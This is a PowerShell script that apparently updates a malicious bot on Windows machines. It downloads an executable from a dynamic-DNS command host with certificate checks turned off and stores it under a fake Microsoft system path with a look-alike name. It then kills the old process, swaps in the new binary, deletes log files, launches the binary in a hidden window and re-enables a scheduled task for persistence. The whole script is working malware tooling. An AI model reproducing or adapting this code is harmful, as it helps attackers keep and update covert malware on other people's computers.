#Requires -RunAsAdministrator

$script:DOWNLOAD_URL = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$script:OLD_EXE      = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'
$script:CURRENT_EXE  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'

$script:OLD_PROC_NAME     = [System.IO.Path]::GetFileNameWithoutExtension($script:OLD_EXE)
$script:CURRENT_PROC_NAME = [System.IO.Path]::GetFileNameWithoutExtension($script:CURRENT_EXE)
$script:CURRENT_TASK_NAME = $script:CURRENT_PROC_NAME
$script:CURRENT_DIR       = Split-Path -Parent $script:CURRENT_EXE
$script:NEW_FILE          = "$($script:CURRENT_EXE).new"
$script:BACKUP_FILE       = "$($script:CURRENT_EXE).old"
$script:UPD_LOG           = Join-Path $script:CURRENT_DIR 'update_log.txt'
$script:IS_MIGRATION      = -not [string]::Equals($script:OLD_EXE, $script:CURRENT_EXE, 'OrdinalIgnoreCase')

[Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$global:ProgressPreference = 'SilentlyContinue'

function Write-Log {
    param([string]$msg)
    $time = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    try {
        Add-Content -Path $script:UPD_LOG -Value "[$time] $msg" -Encoding UTF8 -ErrorAction SilentlyContinue
    } catch {}
}
function Initialize-Logger {
    try {
        "========================================" | Out-File $script:UPD_LOG -Encoding UTF8 -Force
    } catch {}
    Write-Log "=== UPDATE STARTED ==="
    Write-Log "URL: $($script:DOWNLOAD_URL)"
    Write-Log "OLD: $($script:OLD_EXE)"
    Write-Log "TARGET: $($script:CURRENT_EXE)"
}

function Invoke-BotDownload {
    $url = $script:DOWNLOAD_URL
    $nf  = $script:NEW_FILE
    Write-Log "Downloading from: $url"
    Write-Log "Target file: $nf"
    try {
        Remove-Item $nf -Force -ErrorAction SilentlyContinue
        try {
            Start-BitsTransfer -Source $url -Destination $nf -Priority Foreground -ErrorAction Stop
        } catch {
            (New-Object System.Net.WebClient).DownloadFile($url, $nf)
        }
        if (Test-Path $nf) {
            $size = (Get-Item $nf).Length
            if ($size -gt 1048576) {
                $sizeMB = [math]::Round($size / 1MB, 2)
                Write-Log "Downloaded: $sizeMB MB"
                return $true
            }
            Write-Log "File too small: $size bytes"
        }
    } catch {
        Write-Log "Download error: $($_.Exception.Message)"
    }
    Write-Log "FATAL: Download failed"
    return $false
}

function Stop-BotProcess {
    Write-Log "Stopping processes..."
    $oldProc = $script:OLD_PROC_NAME
    $curProc = $script:CURRENT_PROC_NAME
    $updProc = $curProc + "_upd"
    $selfPID = $PID
    Get-Process -Name $oldProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue
    Get-Process -Name $curProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue
    Get-Process -Name $updProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue
    $killByPath = @'
Param($p1, $p2, $selfPID)
Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
Where-Object { ($_.ExecutablePath -eq $p1 -or $_.ExecutablePath -eq $p2) -and $_.ProcessId -ne $selfPID } |
ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
'@
    $p1 = $script:OLD_EXE
    $p2 = $script:CURRENT_EXE
    try {
        powershell.exe -NoProfile -NonInteractive -Command $killByPath -p1 $p1 -p2 $p2 -selfPID $selfPID 2>$null | Out-Null
    } catch {}
    $exePath = $script:CURRENT_EXE
    if (Test-Path $exePath) {
        for ($i = 0; $i -lt 20; $i++) {
            try {
                $fs = [System.IO.File]::Open($exePath, 'Open', 'ReadWrite', 'None')
                $fs.Close()
                $fs.Dispose()
                break
            } catch {
                Start-Sleep -Milliseconds 250
            }
        }
    }
    Write-Log "Processes stopped"
}

function Disable-BotTask {
    $tn = $script:CURRENT_TASK_NAME
    Write-Log "Disabling task: $tn"
    schtasks /End /TN $tn 2>$null | Out-Null
    schtasks /Change /TN $tn /DISABLE 2>$null | Out-Null
}
function Enable-BotTask {
    $tn = $script:CURRENT_TASK_NAME
    Write-Log "Enabling task: $tn"
    schtasks /Change /TN $tn /ENABLE 2>$null | Out-Null
}

function Update-BotBinary {
    if ($script:IS_MIGRATION) {
        Write-Log "Migration mode: OLD != CURRENT"
        $cur = $script:CURRENT_EXE
        $nf  = $script:NEW_FILE
        $bf  = $script:BACKUP_FILE
        if (Test-Path $cur) {
            Remove-Item $bf -Force -ErrorAction SilentlyContinue
            try {
                Rename-Item -Path $cur -NewName $bf -Force -ErrorAction Stop
            } catch {
                Write-Log "Failed to free CURRENT: $($_.Exception.Message)"
                return $false
            }
        }
        try {
            $leaf = Split-Path -Leaf $cur
            Rename-Item -Path $nf -NewName $leaf -Force -ErrorAction Stop
            Write-Log "Migration done: .new -> CURRENT"
            return $true
        } catch {
            Write-Log "Rename failed, fallback to Copy: $($_.Exception.Message)"
            try {
                Copy-Item -Path $nf -Destination $cur -Force -ErrorAction Stop
                Remove-Item $nf -Force -ErrorAction SilentlyContinue
                Write-Log "Migration via Copy success"
                return $true
            } catch {
                if (Test-Path $bf) {
                    Rename-Item -Path $bf -NewName (Split-Path -Leaf $cur) -Force -ErrorAction SilentlyContinue
                }
                Write-Log "FATAL: Migration failed: $($_.Exception.Message)"
                return $false
            }
        }
    }
    Write-Log "Update mode: OLD == CURRENT"
    $cur = $script:CURRENT_EXE
    $bf  = $script:BACKUP_FILE
    $nf  = $script:NEW_FILE
    Remove-Item $bf -Force -ErrorAction SilentlyContinue
    $ok = $false
    for ($i = 1; $i -le 5; $i++) {
        try {
            Rename-Item -Path $cur -NewName $bf -Force -ErrorAction Stop
            $ok = $true
            break
        } catch {
            Write-Log "Attempt $i/5: file busy"
            Start-Sleep -Milliseconds 500
        }
    }
    if (-not $ok) {
        Write-Log "Failed to rename CURRENT to .old"
        return $false
    }
    Write-Log "CURRENT renamed to .old"
    try {
        $leaf = Split-Path -Leaf $cur
        Rename-Item -Path $nf -NewName $leaf -Force -ErrorAction Stop
        Write-Log ".new renamed to CURRENT (atomic)"
        return $true
    } catch {
        Write-Log "Replace failed, rollback: $($_.Exception.Message)"
        try {
            Rename-Item -Path $bf -NewName (Split-Path -Leaf $cur) -Force -ErrorAction Stop
            Write-Log "Rollback success: .old restored"
        } catch {
            Write-Log "FATAL: Rollback failed!"
        }
        return $false
    }
}

function Clear-BotLogs {
    $dir = $script:CURRENT_DIR
    Write-Log "Cleaning *.log in $dir"
    Get-ChildItem -Path $dir -Filter "*.log" -File -ErrorAction SilentlyContinue |
    ForEach-Object {
        try {
            Remove-Item $_.FullName -Force -ErrorAction Stop
            Write-Log "  removed: $($_.Name)"
        } catch {
            Write-Log "  skipped (busy): $($_.Name)"
        }
    }
}

function Start-NewBot {
    Write-Log "Starting new instance..."
    $newProc = Start-Process -FilePath $script:CURRENT_EXE -WorkingDirectory $script:CURRENT_DIR -WindowStyle Hidden -PassThru
    Start-Sleep -Milliseconds 800
    if ($newProc -and -not $newProc.HasExited) {
        Remove-Item $script:NEW_FILE -Force -ErrorAction SilentlyContinue
        Write-Log "New process started (PID: $($newProc.Id))"
        return $true
    } else {
        Write-Log "ERROR: New process failed to start"
        return $false
    }
}
function Remove-OldBackup {
    Start-Sleep -Seconds 3
    if (Test-Path $script:BACKUP_FILE) {
        try {
            Remove-Item $script:BACKUP_FILE -Force -ErrorAction Stop
            Write-Log "Old backup removed"
        } catch {
            Write-Log "Backup busy, scheduling reboot deletion"
            $signature = @'
[DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
public static extern bool MoveFileEx(string lpExistingFileName, string lpNewFileName, int dwFlags);
'@
            try {
                $type = Add-Type -MemberDefinition $signature -Name 'MoveFileExHelper' -Namespace 'Win32' -PassThru
                $type::MoveFileEx($script:BACKUP_FILE, $null, 0x4) | Out-Null
            } catch {}
        }
    }
}


Initialize-Logger
if (-not (Invoke-BotDownload)) { exit 1 }
Stop-BotProcess
Disable-BotTask
if (-not (Update-BotBinary)) {
    $fallback = $null
    if (Test-Path $script:CURRENT_EXE) { $fallback = $script:CURRENT_EXE }
    elseif (Test-Path $script:OLD_EXE) { $fallback = $script:OLD_EXE }
    if ($fallback) {
        Start-Process -FilePath $fallback -WorkingDirectory (Split-Path $fallback) -WindowStyle Hidden -ErrorAction SilentlyContinue
        Write-Log "Fallback: started $fallback"
    } else {
        Write-Log "FATAL: nothing to start!"
    }
    Enable-BotTask
    exit 1
}
Clear-BotLogs
if (-not (Start-NewBot)) {
    Enable-BotTask
    exit 1
}
Remove-OldBackup
Enable-BotTask
Write-Log "=== UPDATE COMPLETED SUCCESSFULLY ==="
exit 0
